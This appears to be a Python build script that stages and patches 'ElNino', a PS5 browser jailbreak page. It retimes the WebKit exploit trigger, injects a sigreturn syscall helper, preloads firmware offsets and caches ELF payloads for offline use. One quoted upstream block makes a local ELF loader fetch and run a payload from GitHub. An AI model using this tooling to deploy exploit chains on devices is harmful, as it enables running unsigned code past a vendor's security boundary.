    "        cleanup();\n"
    "        reject(new Error(`Failed to load script: ${src}`));\n"
    "      };\n"
    "\n"
    "      document.head.appendChild(script);\n"
    "    });\n"
    "  });\n"
    "  return Promise.all(pending);\n"
    "}\n"
    "//#endregion\n"
    "\n"
    "//#region Bootstrap\n"
)
MAIN_CHAIN_OLD = (
    "  await load_script(`src/firmware/offsets/${FW_VERSION}.js`);\n"
    "  if (typeof OFFSETS === 'undefined' || OFFSETS.firmware !== FW_VERSION) {\n"
    "    throw new Error(`Offsets do not match firmware ${FW_VERSION}`);\n"
    "  }\n"
    "  if (OFFSETS.calibrated === false) {\n"
    "    logger.info(`offsets: placeholder values for ${FW_VERSION}`);\n"
    "  }\n"
    "  await load_script(`src/firmware/calibration/${FW_VERSION}.js`);\n"
    "  if (typeof GEOMETRY === 'undefined' || GEOMETRY.firmware !== FW_VERSION) {\n"
    "    throw new Error(`Calibration does not match firmware ${FW_VERSION}`);\n"
    "  }\n"
    "  if (!GEOMETRY.calibrated) {\n"
    "    logger.info(`geometry: placeholder values for ${FW_VERSION}`);\n"
    "  }\n"
    "  await load_script('src/firmware/impl.js');\n"
    "  await load_script('src/webkit/arw.js');\n"
    "  const bootScript = /(?:\\?|&)(?:full|debug|slow)=1\\b/.test(window.location.search)\n"
    " ? 'src/native/boot.original.js'\n"
    " : 'src/native/boot.fast.js';\n"
    " await load_script(bootScript);\n"
    "  await load_script('src/native/rop.js');\n"
    "  await load_script('src/native/call.js');\n"
    "  await load_script('src/native/arena.js');\n"
    "  await load_script('src/userland.js');\n"
    "  await load_script('src/webkit/fontranges-entry.js');\n"
)
MAIN_CHAIN_NEW = (
    "  const bootScript = 'src/native/boot.fast.js';\n"
    "  // Fast startup: offsets, calibration and all eight chain scripts load in\n"
    "  // one parallel batch. Insertion order with async = false keeps the\n"
    "  // original execution order, so offsets and calibration run before\n"
    "  // impl.js and arw.js, which read them at load time.\n"
    "  await load_scripts_parallel([\n"
    "    `src/firmware/offsets/${FW_VERSION}.js`,\n"
    "    `src/firmware/calibration/${FW_VERSION}.js`,\n"
    "    'src/firmware/impl.js',\n"
    "    'src/webkit/arw.js',\n"
    "    bootScript,\n"
    "    'src/native/rop.js',\n"
    "    'src/native/call.js',\n"
    "    'src/native/arena.js',\n"
    "    'src/userland.js',\n"
    "    'src/webkit/fontranges-entry.js',\n"
    "  ]);\n"
    "  if (typeof OFFSETS === 'undefined' || OFFSETS.firmware !== FW_VERSION) {\n"
    "    throw new Error(`Offsets do not match firmware ${FW_VERSION}`);\n"
    "  }\n"
    "  if (OFFSETS.calibrated === false) {\n"
    "    logger.info(`offsets: placeholder values for ${FW_VERSION}`);\n"
    "  }\n"
    "  if (typeof GEOMETRY === 'undefined' || GEOMETRY.firmware !== FW_VERSION) {\n"
    "    throw new Error(`Calibration does not match firmware ${FW_VERSION}`);\n"
    "  }\n"
    "  if (!GEOMETRY.calibrated) {\n"
    "    logger.info(`geometry: placeholder values for ${FW_VERSION}`);\n"
    "  }\n"
    "  window.__ELNO_T_SCRIPTS = Date.now();\n"
    "  logger.info(`Page build ${window.__ELNO_BUILD || 'unknown'} ready in ${((window.__ELNO_T_SCRIPTS - (window.__ELNO_JB_T0 || window.__ELNO_T_SCRIPTS)) / 1000).toFixed(2)} s.`);\n"
)


def _rewrite_text(data: bytes, replacements, label: str) -> bytes:
    crlf = data.count(b"\r\n") > 0 and data.count(b"\r\n") == data.count(b"\r")
    text = data.decode("utf-8")
    if crlf:
        text = text.replace("\r\n", "\n")
    for old, new, what in replacements:
        count = text.count(old)
        if count != 1:
            raise SystemExit(f"{label}: {what}: expected exactly one match, found {count}")
        text = text.replace(old, new)
    if crlf:
        text = text.replace("\n", "\r\n")
    return text.encode("utf-8")


def rewrite_boot_fast(data: bytes) -> bytes:
    return _rewrite_text(
        data,
        [
            (FAST_SPIN_OLD, FAST_SPIN_NEW, "fast spin"),
            (FAST_WAIT_INIT_OLD, FAST_WAIT_INIT_NEW, "fast settle wait"),
            (FAST_WAIT_RESTORE_OLD, FAST_WAIT_RESTORE_NEW, "fast settle wait after GPU DMA"),
            (FAST_GPU_LONG_OLD, FAST_GPU_LONG_NEW, "fast long GPU DMA wait"),
            (FAST_GPU_FIRST_OLD, FAST_GPU_FIRST_NEW, "fast first GPU wait"),
        ],
        "ElNino src/native/boot.fast.js",
    )


def rewrite_arw(data: bytes) -> bytes:
    out = _rewrite_text(
        data,
        [
            (ARW_CAL_TIMER_OLD, ARW_CAL_TIMER_NEW, "fast calibration delay"),
            (ARW_TRIGGER_TIMER_OLD, ARW_TRIGGER_TIMER_NEW, "fast exploit trigger delay"),
        ],
        "ElNino src/webkit/arw.js",
    )
    cap_old = ARW_RANGE_OLD.encode("utf-8")
    cap_new = ARW_RANGE_NEW.encode("utf-8")
    # The source snapshot may already hold the wider cap; then check it is there.
    if out.count(cap_old) == 7:
        out = out.replace(cap_old, cap_new)
    elif out.count(cap_old) != 0 or out.count(cap_new) != 8:
        raise SystemExit(
            f"ElNino src/webkit/arw.js: heap range cap: expected 7 old or 8 new, found {out.count(cap_old)} old, {out.count(cap_new)} new"
        )
    return out


def rewrite_fontranges_entry(data: bytes) -> bytes:
    out = _rewrite_text(
        data,
        [
            (FR_STATE_OLD, FR_STATE_NEW, "walk state"),
            (FR_HELPERS_OLD, FR_HELPERS_NEW, "walk helpers"),
            (FR_CHECK_OLD, FR_CHECK_NEW, "observer table reset"),
            (FR_IMPL_OLD, FR_IMPL_NEW, "observer weak pointer candidates"),
            (FR_OBSERVER_OLD, FR_OBSERVER_NEW, "observer retry"),
            (FR_WRAPPER_OLD, FR_WRAPPER_NEW, "callable wrapper retry"),
            (FR_FUNCTION_OLD, FR_FUNCTION_NEW, "function vtable retry"),
            (FR_YIELD_OLD, FR_YIELD_NEW, "fast walk yield"),
            (FR_HANDOFF_BOOT_OLD, FR_HANDOFF_BOOT_NEW, "native chain timer"),
        ],
        "ElNino src/webkit/fontranges-entry.js",
    )
    if out.count(FR_STAGE_DELAY_OLD.encode("utf-8")) != 2:
        raise SystemExit("ElNino src/webkit/fontranges-entry.js: stage delay: expected exactly two matches")
    return out.replace(FR_STAGE_DELAY_OLD.encode("utf-8"), FR_STAGE_DELAY_NEW.encode("utf-8"))


def _replace_once(data: bytes, old: bytes, new: bytes, label: str) -> bytes:
    count = data.count(old)
    if count != 1:
        raise SystemExit(f"{label}: expected exactly one match, found {count}")
    return data.replace(old, new)


def rewrite_index(data: bytes) -> bytes:
    data = _replace_once(
        data,
        b'<html lang="en">\n',
        b'<html lang="en" manifest="/elnino.appcache">\n',
        "ElNino index.html html tag",
    )
    data = _replace_once(
        data,
        b"    <title>ElNino \xe2\x80\x94 PS5 14.22 / 14.23 FontRanges native bootstrap</title>\n",
        f"    <title>{PAGE_TITLE}</title>\n".encode("utf-8"),
        "ElNino index.html title",
    )
    data = _replace_once(
        data,
        b'    <link rel="stylesheet" href="styles.css" />\n',
        b'    <link rel="stylesheet" href="styles.css" />\n'
        b'    <link rel="stylesheet" href="menu.css" />\n'
        b'    <link rel="stylesheet" href="jailbreak.css" />\n',
        "ElNino index.html stylesheet link",
    )
    # Preload the scripts src/main.js inserts later, so their download overlaps
    # the HTML and menu.js parse, and preload the offsets and calibration files
    # for every supported firmware. boot.fast.js is the only boot script now;
    # ?safe=1 on boot.fast.js keeps the upstream timings for one load.
    preloads = [
        "src/main.js",
        "src/core.js",
        "src/firmware/supported.js",
        "src/native/boot.fast.js",
        "src/firmware/impl.js",
        "src/webkit/arw.js",
        "src/native/rop.js",
        "src/native/call.js",
        "src/native/arena.js",
        "src/userland.js",
        "src/webkit/fontranges-entry.js",
    ]
    for fw in PRELOAD_FIRMWARES:
        preloads.append(f"src/firmware/offsets/{fw}.js")
        preloads.append(f"src/firmware/calibration/{fw}.js")
    preload_block = b"".join(
        f'    <link rel="preload" as="script" href="{src}" />\n'.encode("utf-8")
        for src in preloads
    )
    data = _replace_once(
        data,
        b'    <link rel="stylesheet" href="jailbreak.css" />\n',
        b'    <link rel="stylesheet" href="jailbreak.css" />\n' + preload_block,
        "ElNino index.html script preloads",
    )
    # Custom hero header replaces the upstream ElNino header.
    data = _replace_once(
        data,
        UPSTREAM_INTRO.encode("utf-8"),
        HERO_SECTION.encode("utf-8"),
        "ElNino index.html intro header",
    )
    data = _replace_once(
        data,
        b"    </main>\n",
        HINT_SECTION.encode("utf-8")
        + b"\n"
        + TOOLS_SECTION.encode("utf-8")
        + b"\n"
        + MENU_SECTION.encode("utf-8")
        + b"\n    </main>\n",
        "ElNino index.html main end",
    )
    data = _replace_once(
        data,
        OLD_BOOTSTRAP.encode("utf-8"),
        NEW_BOOTSTRAP.encode("utf-8"),
        "ElNino index.html bootstrap script",
    )
    return data


# ---------------------------------------------------------------------------
# src/main.js overlay.
#
# Upstream auto-loads Payload Manager 3 s after success: it navigates the page
# to elfldr's ?uri endpoint, and elfldr fetches the ELF from
# raw.githubusercontent.com. That leaves this page and needs internet, so this
# build removes that block. The payload menu offers Payload Manager and all
# other payloads instead (also offline, from the AppCache).
# ---------------------------------------------------------------------------
MAIN_AUTOLOAD_OLD = (
    "\n"
    "  // Chain is done and elfldr is up on 127.0.0.1:9021. Auto-load the Payload\n"
    "  // Manager the same way the working button does: a TOP-LEVEL NAVIGATION to\n"
    "  // elfldr's ?uri endpoint (NOT XHR -- a navigation to http://127.0.0.1 is not\n"
    "  // mixed-content-blocked, so this works from https/GitHub too). elfldr\n"
    "  // downloads + spawns pldmgr itself. We wait a moment so elfldr has bound 9021.\n"
    "  try {\n"
    "    // NOTE: must be an UNCOMPRESSED host. GitHub Pages (and many CDNs) gzip\n"
    "    // this .elf (Content-Encoding: gzip), which elfldr's sceHttp fetch cannot\n"
    "    // handle -- it mallocs Content-Length (the COMPRESSED size) and reads gzip\n"
    "    // bytes, so the ELF is corrupt/truncated. raw.githubusercontent.com serves\n"
    "    // it raw: application/octet-stream, real Content-Length, no gzip, 200 direct\n"
    "    // (no redirect). Change the owner/repo/branch here if you fork or rename.\n"
    "    const pmUrl = 'https://raw.githubusercontent.com/BreadJS/elnino/main/payloads/pldmgr_v0.6.6.elf';\n"
    "    const dest = 'http://127.0.0.1:9021/?uri=' + encodeURIComponent(pmUrl);\n"
    "    logger.info('');\n"
    "    logger.info('=== Jailbreak complete \u2014 loading PS5 Payload Manager v0.6.6 now\u2026 ===');\n"
    "    logger.info(`via elfldr: ${dest}`);\n"
    "    setTimeout(() => { try { window.location.href = dest; } catch (e) {} }, 3000);\n"
    "  } catch (e) {\n"
    "    logger.error(`pldmgr autoload: ${(e && e.message) || e}`);\n"
    "  }\n"
)
MAIN_SUCCESS_OLD = (
    "  show_success();\n"
    "  logger.info(`pid = ${result.verdict}`);\n"
    "}\n"
)
MAIN_SUCCESS_NEW = (
    "  const elnoSecs = (Math.max(0, Date.now() - (window.__ELNO_JB_T0 || Date.now())) / 1000).toFixed(2);\n"
    "  window.__ELNO_JB_SECS = elnoSecs;\n"
    "  const elnoWalk = window.__ELNO_T_NATIVE && window.__ELNO_T_SCRIPTS ? (window.__ELNO_T_NATIVE - window.__ELNO_T_SCRIPTS) / 1000 : 0;\n"
    "  const elnoNative = window.__ELNO_T_NATIVE ? (Date.now() - window.__ELNO_T_NATIVE) / 1000 : 0;\n"
    "  show_success();\n"
    "  logger.info(`pid = ${result.verdict}`);\n"
    "  logger.info(`Jailbreak time: ${elnoSecs} s (safe timing: ${window.__PS5_SAFE_TIMING ? 'on' : 'off'}; WebKit walk ${elnoWalk.toFixed(2)} s, native chain ${elnoNative.toFixed(2)} s).`);\n"
    "  try {\n"
    "    if (typeof window.elnoJailbreakSuccess === 'function') window.elnoJailbreakSuccess(result);\n"
    "  } catch (ignoreJailbreakUi) {}\n"
    "  try {\n"
    "    elnino_menu_open(result);\n"
    "  } catch (menuError) {\n"
    "    logger.log('[!]', 'Payload menu failed: ' + ((menuError && menuError.message) || menuError));\n"
    "  }\n"
    "}\n"
)
# Chain failure and early exits: report the failure to the page hooks if any.
MAIN_FAIL_OLD = (
    "  if (!result.ok) {\n"
    "    logger.error(`verdict: ${result.verdict}`);\n"
    "    return;\n"
    "  }\n"
)
MAIN_FAIL_NEW = (
    "  if (!result.ok) {\n"
    "    logger.error(`verdict: ${result.verdict}`);\n"
    "    try {\n"
    "      if (typeof window.elnoJailbreakFail === 'function') window.elnoJailbreakFail(result.verdict);\n"
    "    } catch (ignoreJailbreakUi) {}\n"
    "    return;\n"
    "  }\n"
)
MAIN_UNSUPPORTED_OLD = (
    "    set_status('Unsupported firmware');\n"
    "    return;\n"
)
MAIN_UNSUPPORTED_NEW = (
    "    set_status('Unsupported firmware');\n"
    "    try {\n"
    "      if (typeof window.elnoJailbreakFail === 'function') window.elnoJailbreakFail('Firmware ' + FW_VERSION + ' is not supported.');\n"
    "    } catch (ignoreJailbreakUi) {}\n"
    "    return;\n"
)
MAIN_CATCH_OLD = "main().catch((error) => logger.error((error && error.stack) || error));\n"
MAIN_CATCH_NEW = (
    "main().catch((error) => {\n"
    "  logger.error((error && error.stack) || error);\n"
    "  try {\n"
    "    if (typeof window.elnoJailbreakFail === 'function') window.elnoJailbreakFail((error && error.message) || 'The jailbreak chain failed.');\n"
    "  } catch (ignoreJailbreakUi) {}\n"
    "});\n"
)
# AppCache matches URLs exactly, so drop the ?v=<timestamp> cache-busting
# query. The elnino.appcache build hash controls when the browser fetches the
# chain scripts again.
MAIN_CACHE_BUST_OLD = "    script.src = src.includes('?') ? src : `${src}?v=${CACHE_TAG}`;\n"
MAIN_CACHE_BUST_NEW = "    script.src = src;\n"
# Tell the payload menu the detected firmware at once (chip and card lists).
MAIN_FW_HOOK_OLD = "  show_firmware(FW_VERSION, fw_supported);\n"
MAIN_FW_HOOK_NEW = (
    "  show_firmware(FW_VERSION, fw_supported);\n"
    "  try {\n"
    "    if (typeof elno_menu_refresh_fw === 'function') elno_menu_refresh_fw();\n"
    "  } catch (ignoreMenuFw) {}\n"
)


def rewrite_main_js(data: bytes) -> bytes:
    return _rewrite_text(
        data,
        [
            (MAIN_AUTOLOAD_OLD, "", "pldmgr autoload block"),
            (MAIN_SUCCESS_OLD, MAIN_SUCCESS_NEW, "success block"),
            (MAIN_FAIL_OLD, MAIN_FAIL_NEW, "chain failure hook"),
            (MAIN_UNSUPPORTED_OLD, MAIN_UNSUPPORTED_NEW, "unsupported firmware hook"),
            (MAIN_CATCH_OLD, MAIN_CATCH_NEW, "main catch hook"),
            (MAIN_CACHE_BUST_OLD, MAIN_CACHE_BUST_NEW, "cache-busting line"),
            (MAIN_FW_HOOK_OLD, MAIN_FW_HOOK_NEW, "firmware hook"),
            (MAIN_LOADER_OLD, MAIN_LOADER_NEW, "parallel script loader"),
            (MAIN_CORE_OLD, MAIN_CORE_NEW, "parallel core and supported load"),
            (MAIN_CHAIN_OLD, MAIN_CHAIN_NEW, "parallel chain loading"),
        ],
        "ElNino src/main.js",
    )


def inject_chain_syscall(data: bytes) -> bytes:
    anchor_tail = b"if (false) {\r\n"
    return _replace_once(
        data,
        BOOT_P12_FRAME_ANCHOR,
        BOOT_P12_FRAME_ANCHOR[: -len(anchor_tail)]
        + ELNO_CHAIN_SYSCALL_HELPER
        + anchor_tail,
        "ElNino boot.fast.js chain syscall helper",
    )


def _app_cache_files(stage: Path) -> list:
    files = []
    for path in sorted(stage.rglob("*")):
        if not path.is_file() or path.name.startswith("."):
            continue
        rel = path.relative_to(stage).as_posix()
        if rel == APP_CACHE_MANIFEST:
            continue
        files.append((rel, path))
    return files


def write_app_cache(stage: Path, online_only_payloads=()) -> str:
    """Write the HTML5 AppCache manifest for offline use.

    The page declares manifest="/elnino.appcache". The PS5 browser downloads
    every CACHE entry once while online, then serves the page, scripts,
    elfldr.elf and the payload ELFs from the cache when there is no network.

    index.html is not listed: the site serves the page at "/" (the master
    entry) and redirects /index.html to "/", and AppCache rejects redirecting
    entries. Its bytes are still in the build hash, so a page change refreshes
    the cache. The build hash changes when any staged file changes, which is
    how the browser notices that it must download the cache again.

    Files in APP_CACHE_ONLINE_ONLY (boot.js and boot.original.js) and payloads
    marked needsInternet (online_only_payloads) are not listed. They stay out
    of the cache so its total size stays under the size known to fit on the
    PS5 (APP_CACHE_MAX_BYTES).
    """
    files = _app_cache_files(stage)
    digest = hashlib.sha256()
    for rel, path in files:
        digest.update(rel.encode("utf-8") + b"\0" + hashlib.sha256(path.read_bytes()).digest())
    lines = [
        "CACHE MANIFEST",
        "# ElNino Payload Menu offline cache",
        f"# build: {digest.hexdigest()[:16]}",
        "# Generated by tools/build_site.py. The build line changes when any staged file changes.",
        "",
        "CACHE:",
        "/",
    ]
    skip = set(APP_CACHE_ONLINE_ONLY) | set(online_only_payloads)
    for rel, _ in files:
        if rel == APP_CACHE_INDEX or rel in skip:
            continue
        lines.append("/" + rel)
    lines += ["", "NETWORK:", "*", ""]
    text = "\n".join(lines)
    (stage / APP_CACHE_MANIFEST).write_bytes(text.encode("utf-8"))
    return text


def stage_site(stage: Path) -> None:
    if stage.exists():
        shutil.rmtree(stage)
    stage.mkdir(parents=True)

    upstream_note = ELNINO_SRC / "UPSTREAM.txt"
    if not upstream_note.is_file() or ELNINO_COMMIT not in upstream_note.read_text(encoding="utf-8"):
        raise SystemExit(
            f"site/elnino is not the pinned ElNino snapshot {ELNINO_COMMIT}"
        )

    # Copy the upstream page, minus notes that are not part of the site.
    for src in sorted(ELNINO_SRC.rglob("*")):
        rel = src.relative_to(ELNINO_SRC)
        if rel.as_posix() in SKIP_ELNINO_FILES or rel.as_posix() in APP_CACHE_ONLINE_ONLY:
            continue
        dest = stage / rel
        if src.is_dir():
            dest.mkdir(parents=True, exist_ok=True)
        else:
            dest.parent.mkdir(parents=True, exist_ok=True)
            shutil.copyfile(src, dest)

    (stage / "index.html").write_bytes(rewrite_index((stage / "index.html").read_bytes()))
    (stage / "src" / "main.js").write_bytes(rewrite_main_js((stage / "src" / "main.js").read_bytes()))
    (stage / "src" / "native" / "boot.fast.js").write_bytes(
        rewrite_boot_fast(inject_chain_syscall((stage / "src" / "native" / "boot.fast.js").read_bytes()))
    )
    (stage / "src" / "webkit" / "arw.js").write_bytes(
        rewrite_arw((stage / "src" / "webkit" / "arw.js").read_bytes())
    )
    (stage / "src" / "webkit" / "fontranges-entry.js").write_bytes(
        rewrite_fontranges_entry((stage / "src" / "webkit" / "fontranges-entry.js").read_bytes())
    )

    shutil.copyfile(MENU_SRC / "menu.js", stage / "src" / "menu.js")
    shutil.copyfile(MENU_SRC / "jailbreak.js", stage / "src" / "jailbreak.js")
    shutil.copyfile(MENU_SRC / "menu.css", stage / "menu.css")
    shutil.copyfile(MENU_SRC / "jailbreak.css", stage / "jailbreak.css")

    manifest = json.loads((MENU_SRC / "payloads.json").read_text(encoding="utf-8"))
    if manifest.get("targetFirmware") != "14.23":
        raise SystemExit("payloads.json: targetFirmware must be 14.23")
    supported_fws = manifest.get("supportedFirmwares")
    if (
        not isinstance(supported_fws, list)
        or not supported_fws
        or any(not isinstance(fw, str) for fw in supported_fws)
        or "14.23" not in supported_fws
    ):
        raise SystemExit("payloads.json: supportedFirmwares must be a list of firmware strings with 14.23")
    for item in manifest.get("works", []):
        fws = item.get("firmwares")
        if (
            not isinstance(fws, list)
            or not fws
            or any(fw not in supported_fws for fw in fws)
            or "14.23" not in fws
        ):
            raise SystemExit(
                f"payloads.json: {item.get('id')} needs a firmwares list from supportedFirmwares (with 14.23)"
            )
        need = item.get("needs")
        if need and need not in [w.get("id") for w in manifest.get("works", [])]:
            raise SystemExit(f"payloads.json: {item.get('id')} needs unknown payload {need!r}")

    payload_dir = stage / "payloads"
    payload_dir.mkdir(exist_ok=True)
    referenced = set()
    payload_bytes = 0
    for item in manifest.get("works", []):
        rel = item.get("file", "")
        if not rel.startswith("payloads/") or "/" in rel[len("payloads/"):]:
            raise SystemExit(f"payloads.json: bad payload path {rel!r}")
        name = rel[len("payloads/"):]
        src = PAYLOAD_SRC / name
        if not src.is_file():
            raise SystemExit(f"missing payload file: {src}")
        data = src.read_bytes()
        if data[:4] != b"\x7fELF":
            raise SystemExit(f"payload is not an ELF file: {src}")
        sha = hashlib.sha256(data).hexdigest()
        if len(data) != item.get("size") or sha != item.get("sha256"):
            raise SystemExit(
                f"payload metadata mismatch for {name}: size={len(data)} sha256={sha}"
            )
        (payload_dir / name).write_bytes(data)
        referenced.add(name)
        payload_bytes += len(data)
    for extra in sorted(PAYLOAD_SRC.glob("*.elf")):
        if extra.name not in referenced:
            raise SystemExit(f"payload file is not in the menu manifest: {extra.name}")
    manifest_tmp = payload_dir / "manifest.json"
    manifest_tmp.write_text(
        json.dumps(manifest, indent=2, ensure_ascii=False) + "\n", encoding="utf-8"
    )

    # Payloads marked needsInternet are copied to the stage (Send downloads them
    # from there) but stay out of the offline cache: the cache holds about
    # 9.4 MB on the PS5 browser and the five smaller payloads fill most of it.
    needs_internet = tuple(
        sorted(item["file"] for item in manifest.get("works", []) if item.get("needsInternet"))
    )
    # The offline cache manifest is written after every other staged file, so
    # it can list and hash all of them.
    cache_text = write_app_cache(stage, needs_internet)
    # Stamp the page with the cache build hash so the on-screen log shows which
    # build ran (a stale offline cache shows the earlier hash or none at all).
    build_id = re.search(r"^# build: ([0-9a-f]{16})$", cache_text, re.MULTILINE).group(1)
    index_path = stage / "index.html"
    index_stamped = index_path.read_text(encoding="utf-8")
    if index_stamped.count("__ELNO_BUILD__") != 1:
        raise SystemExit("index.html must contain the build placeholder exactly once")
    index_path.write_text(index_stamped.replace("__ELNO_BUILD__", build_id), encoding="utf-8")

    # Sanity checks on the finished stage.
    index_text = (stage / "index.html").read_text(encoding="utf-8")
    for marker in (
        'id="payload-menu"',
        'id="payload-menu-body"',
        'id="payload-menu-fw"',
        'id="payload-menu-offline"',
        'href="menu.css"',
        'href="jailbreak.css"',
        'src="src/menu.js"',
        'src="src/jailbreak.js"',
        'window.elnoStartChain = function ()',
        "script.src = 'src/main.js';",
        "window.__PS5_SAFE_TIMING = /(?:\\?|&)safe=1\\b/.test(window.location.search);",
        "window.__ELNO_BUILD = '",
        'manifest="/elnino.appcache"',
        'ElNino Payload Menu \u2014 PS5 14.00 \u2013 14.42',
        'id="elno-tools"',
        'id="elno-hint"',
        'This page is not responding. Stop loading it?',
        'If the logs stop, restart the PS5 and retry.',
        'id="elno-clear-cache"',
        '>Clear cache and cookies</button>',
        'id="elno-reload"',
        '>Reload page</button>',
        'id="elno-check-loader"',
        '>Check ELF loader</button>',
        'id="elno-copy-logs"',
        '>Copy logs</button>',
        'id="elno-clear-msg"',
        'id="elno-jailbreak-note"',
        'The jailbreak takes 3 seconds.',
        'id="elno-autoload-toggle"',
        'Auto-send Payload Manager: off',
        'id="elno-autoload-warn"',
        'Whatever happens is not my fault.',
        'id="elno-rgb"',
        'Jailbreak site upgraded by kaister made by ascend and breadjs',
        'document.body.appendChild(script);',
    ):
        if marker not in index_text:
            raise SystemExit(f"index.html is missing {marker}")
    if "applicationCache" in index_text:
        raise SystemExit("index.html must not wait for the offline cache")
    if "window.elnoStartChain = function ()" not in index_text:
        raise SystemExit("index.html is missing the chain starter")
    for gone in (
        'id="elno-arena"',
        'id="elno-chain-scene"',
        'id="elno-chains"',
        'id="elno-prompt"',
        'id="elno-burst"',
        'id="elno-sparks"',
        'id="elno-achievement"',
        'elno-ps5',
        'Starting the jailbreak...',
        "It's Now At Your Commands...",
    ):
        if gone in index_text:
            raise SystemExit(f"index.html must not contain the chain system markup: {gone}")
    if "__ELNO_BUILD__" in index_text:
        raise SystemExit("index.html build placeholder was not stamped")
    if index_text.index('id="elno-clear-cache"') > index_text.index('id="payload-menu"'):
        raise SystemExit("the clear-cache toolbar must sit above the payload menu")
    if index_text.index('id="elno-hint"') > index_text.index('id="elno-tools"'):
        raise SystemExit("the PS5 note must sit above the tools row")
    if index_text.count('manifest="/elnino.appcache"') != 1:
        raise SystemExit("index.html must declare the offline cache manifest exactly once")
    appcache_text = (stage / APP_CACHE_MANIFEST).read_text(encoding="utf-8")
    if not appcache_text.startswith("CACHE MANIFEST\n"):
        raise SystemExit("elnino.appcache does not start with CACHE MANIFEST")
    if "\nNETWORK:\n*\n" not in appcache_text:
        raise SystemExit("elnino.appcache has no NETWORK section")
    if not re.search(r"^# build: [0-9a-f]{16}$", appcache_text, re.MULTILINE):
        raise SystemExit("elnino.appcache has no build hash line")
    appcache_lines = {line for line in appcache_text.splitlines() if line.startswith("/")}
    if "/" not in appcache_lines:
        raise SystemExit("elnino.appcache does not list the page root")
    if "/index.html" in appcache_lines:
        raise SystemExit("elnino.appcache must not list /index.html (it redirects to /)")
    if "/" + APP_CACHE_MANIFEST in appcache_lines:
        raise SystemExit("elnino.appcache must not list itself")
    skip_cache = set(APP_CACHE_ONLINE_ONLY) | set(needs_internet)
    staged_urls = {
        "/" + rel
        for rel, _ in _app_cache_files(stage)
        if rel != APP_CACHE_INDEX and rel not in skip_cache
    }
    missing = sorted(staged_urls - appcache_lines)
    extra = sorted(appcache_lines - staged_urls - {"/"})
    if missing or extra:
        raise SystemExit(f"elnino.appcache does not match the staged files: missing={missing} extra={extra}")
    for rel in APP_CACHE_ONLINE_ONLY:
        if "/" + rel in appcache_lines:
            raise SystemExit(f"elnino.appcache must not list the dropped file /{rel}")
        if (stage / rel).exists():
            raise SystemExit(f"dropped file is still in the stage: {rel}")
    for rel in needs_internet:
        if "/" + rel in appcache_lines:
            raise SystemExit(f"elnino.appcache must not list the online-only payload /{rel}")
        if not (stage / rel).is_file():
            raise SystemExit(f"online-only payload is missing from the stage: {rel}")
    for need in (
        "/elfldr.elf",
        "/payloads/manifest.json",
        "/src/menu.js",
        "/src/jailbreak.js",
        "/jailbreak.css",
        "/src/main.js",
        "/src/native/boot.fast.js",
        "/src/webkit/fontranges-entry.js",
    ):
        if need not in appcache_lines:
            raise SystemExit(f"elnino.appcache is missing {need}")
    for item in manifest.get("works", []):
        url = "/" + item["file"]
        if item.get("needsInternet"):
            if url in appcache_lines:
                raise SystemExit(f"elnino.appcache must not list the online-only payload {url}")
        elif url not in appcache_lines:
            raise SystemExit(f"elnino.appcache is missing payload {url}")
    cache_bytes = sum(
        (stage / APP_CACHE_INDEX).stat().st_size if line == "/" else (stage / line.lstrip("/")).stat().st_size
        for line in appcache_lines
    )
    if cache_bytes > APP_CACHE_MAX_BYTES:
        raise SystemExit(
            f"offline cache is {cache_bytes} bytes, over the {APP_CACHE_MAX_BYTES} byte limit"
        )
    if "breadjs.github.io" in index_text:
        raise SystemExit("index.html still has the online fallback")
    for unwanted in ("LICENSE", "tools/host.js"):
        if (stage / unwanted).exists():
            raise SystemExit(f"{unwanted} must not be staged (see SKIP_ELNINO_FILES and the workflow)")
    for fw in supported_fws:
        for kind in ("offsets", "calibration"):
            url = f"/src/firmware/{kind}/{fw}.js"
            if url not in appcache_lines:
                raise SystemExit(f"elnino.appcache is missing {url}")
    if index_text.index('src="src/menu.js"') > index_text.index("script.src = 'src/main.js';"):
        raise SystemExit("index.html must load src/menu.js before src/main.js")
    if index_text.index('src="src/jailbreak.js"') > index_text.index("script.src = 'src/main.js';"):
        raise SystemExit("index.html must load src/jailbreak.js before src/main.js")
    main_text = (stage / "src" / "main.js").read_text(encoding="utf-8")
    if "?v=" in main_text:
        raise SystemExit("main.js still has cache-busting query strings; AppCache cannot match them")
    if main_text.count("script.src = src;") != 2:
        raise SystemExit("main.js script URLs must be plain (AppCache matches them exactly)")
    if "elnino_menu_open(result);" not in main_text:
        raise SystemExit("main.js does not call elnino_menu_open() after success")
    if main_text.index("show_success();") > main_text.index("elnino_menu_open(result);"):
        raise SystemExit("main.js calls the payload menu before show_success()")
    for banned in ("?uri=", "raw.githubusercontent.com", "pldmgr autoload", "window.location.href = dest"):
        if banned in main_text:
            raise SystemExit(f"main.js still has the upstream pldmgr auto-load ({banned})")
    if main_text.index("show_firmware(FW_VERSION, fw_supported);") > main_text.index("elno_menu_refresh_fw();"):
        raise SystemExit("main.js does not refresh the payload menu after firmware detection")
    if "function load_scripts_parallel(sources)" not in main_text:
        raise SystemExit("main.js does not load the chain scripts in parallel")
    for name in (
        "src/firmware/impl.js",
        "src/webkit/arw.js",
        "src/native/rop.js",
        "src/native/call.js",
        "src/native/arena.js",
        "src/userland.js",
        "src/webkit/fontranges-entry.js",
    ):
        if f"await load_script('{name}')" in main_text:
            raise SystemExit(f"main.js still loads {name} one by one")
        if f"'{name}'," not in main_text:
            raise SystemExit(f"main.js parallel load list is missing {name}")
    if "await load_script(bootScript);" in main_text or "    bootScript," not in main_text:
        raise SystemExit("main.js does not load the boot script with the parallel batch")
    if (
        "await load_script('src/core.js')" in main_text
        or "await load_script('src/firmware/supported.js')" in main_text
        or "['src/core.js', 'src/firmware/supported.js']" not in main_text
    ):
        raise SystemExit("main.js does not load core.js and supported.js in parallel")
    if (
        "await load_script(`src/firmware/offsets/" in main_text
        or "await load_script(`src/firmware/calibration/" in main_text
        or "`src/firmware/offsets/${FW_VERSION}.js`," not in main_text
        or "`src/firmware/calibration/${FW_VERSION}.js`," not in main_text
    ):
        raise SystemExit("main.js does not load offsets and calibration with the parallel batch")
    boot_text = (stage / "src" / "native" / "boot.fast.js").read_text(encoding="utf-8")
    if boot_text.count("window.elnino_chain_syscall = ") != 1:
        raise SystemExit("boot.fast.js does not expose the chain syscall helper")
    helper_tail = boot_text.split("window.elnino_chain_syscall = ")[1][:1200]
    for ref in (
        "triggerK1(stage.backing + JMPBUF_ORIG, targets.setjmp_fn);",
        "setupSigCall(SIGRET_NO, stage.backing + UC_OFF);",
        "targets.longjmp_fn",
    ):
        if ref not in helper_tail:
            raise SystemExit("boot.fast.js chain syscall helper does not use the sigreturn path")
